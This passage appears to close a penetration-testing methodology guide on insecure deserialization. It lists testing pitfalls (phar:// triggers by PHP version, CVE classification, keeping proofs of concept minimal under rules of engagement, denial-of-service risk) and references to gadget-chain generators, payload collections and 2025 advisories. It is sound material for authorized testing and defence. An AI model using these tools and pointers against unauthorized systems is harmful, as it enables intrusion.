- **phar:// triggers are subtle** — on PHP <= 7.x the deserialize happens on *any* filesystem function touching the path; on PHP 8.0+ wrapper access no longer unserializes metadata, so a phar finding on PHP 8 without a `getMetadata()` call is an over-claim. Prove the trigger and the version.
- **CVE-2025-53771 is an authentication bypass (CWE-287)**, the other half of ToolShell, not a deserialization CVE.
- **RCE is loud and irreversible** — a single exec spawns a child process EDR will flag; keep PoCs to OAST + one benign command, and respect blast-radius rules in the RoE.
- **Large/compressed payloads** can DoS the target during deserialization (billion-laughs-style) — don't fuzz blindly on production.

## Key References

- CWE-502 (Deserialization of Untrusted Data), CWE-915 (improperly controlled modification of object attributes); OWASP A08:2021 / A08:2025; WSTG-INPV-11; CAPEC-586; ATT&CK T1190, T1059.
- PortSwigger Web Security Academy — Insecure deserialization — https://portswigger.net/web-security/deserialization
- ysoserial — https://github.com/frohoff/ysoserial ; ysoserial.net — https://github.com/pwntester/ysoserial.net ; phpggc — https://github.com/ambionics/phpggc
- Munoz & Mirosh — Friday the 13th JSON Attacks (BH 2017) — https://www.blackhat.com/docs/us-17/thursday/us-17-Munoz-Friday-The-13th-Json-Attacks.pdf
- Sam Thomas — phar:// deserialization (BH 2018) — https://i.blackhat.com/us-18/Thu-August-9/us-18-Thomas-Its-A-PHP-Unserialization-Vulnerability-Jim-But-Not-As-We-Know-It.pdf
- OWASP Stuttgart — Deserialization in recent Java versions (2024) — https://owasp.org/www-chapter-stuttgart/assets/slides/2024-12-10_Exploiting_deserialization_vulnerabilities_in_recent_Java_versions.pdf
- SANS ISC — Stealing Machine Keys / ViewState (2025) — https://isc.sans.edu/diary/32174 ; CVE-2025-53770 — https://nvd.nist.gov/vuln/detail/CVE-2025-53770 ; CVE-2025-53690 (Sitecore) — https://www.sonicwall.com/blog/critical-viewstate-deserialization-zero-day-in-sitecore-cve-2025-53690
- Mandiant / Google Cloud — Hunting Deserialization Exploits — https://cloud.google.com/blog/topics/threat-intelligence/hunting-deserialization-exploits
- USENIX Security 2025 — gadget-chain mining (FLASH) — https://www.usenix.org/conference/usenixsecurity25/presentation/zhang-yiheng ; marshalsec — https://github.com/mbechler/marshalsec
- CVEs — CVE-2025-53770 / CVE-2025-53771 (SharePoint ToolShell), CVE-2025-53690 (Sitecore ViewState), CVE-2025-55182 (React2Shell), CVE-2025-59287 (WSUS), CVE-2025-10035 (GoAnywhere), CVE-2025-54236 (Adobe Commerce), CVE-2025-23120 / CVE-2024-40711 (Veeam), CVE-2025-32434 (PyTorch), CVE-2025-10155 (picklescan) — https://www.cve.org/
- Microsoft Threat Intelligence — publicly disclosed ASP.NET machine keys (2025-02-06) — https://www.microsoft.com/en-us/security/blog/2025/02/06/code-injection-attacks-using-publicly-disclosed-asp-net-machine-keys/
- Badsecrets — https://github.com/blacklanternsecurity/badsecrets
- PHP 8.0 UPGRADING (Phar metadata) — https://github.com/php/php-src/blob/PHP-8.0/UPGRADING
- React — CVE-2025-55182 advisory (2025-12-03) — https://react.dev/blog/2025/12/03/critical-security-vulnerability-in-react-server-components
- HackTricks — Deserialization — https://book.hacktricks.xyz/pentesting-web/deserialization ; PayloadsAllTheThings — Insecure Deserialization — https://github.com/swisskyrepo/PayloadsAllTheThings/tree/master/Insecure%20Deserialization
- Companion files in this folder: [`arsenal.md`](arsenal.md), [`bypasses.md`](bypasses.md)
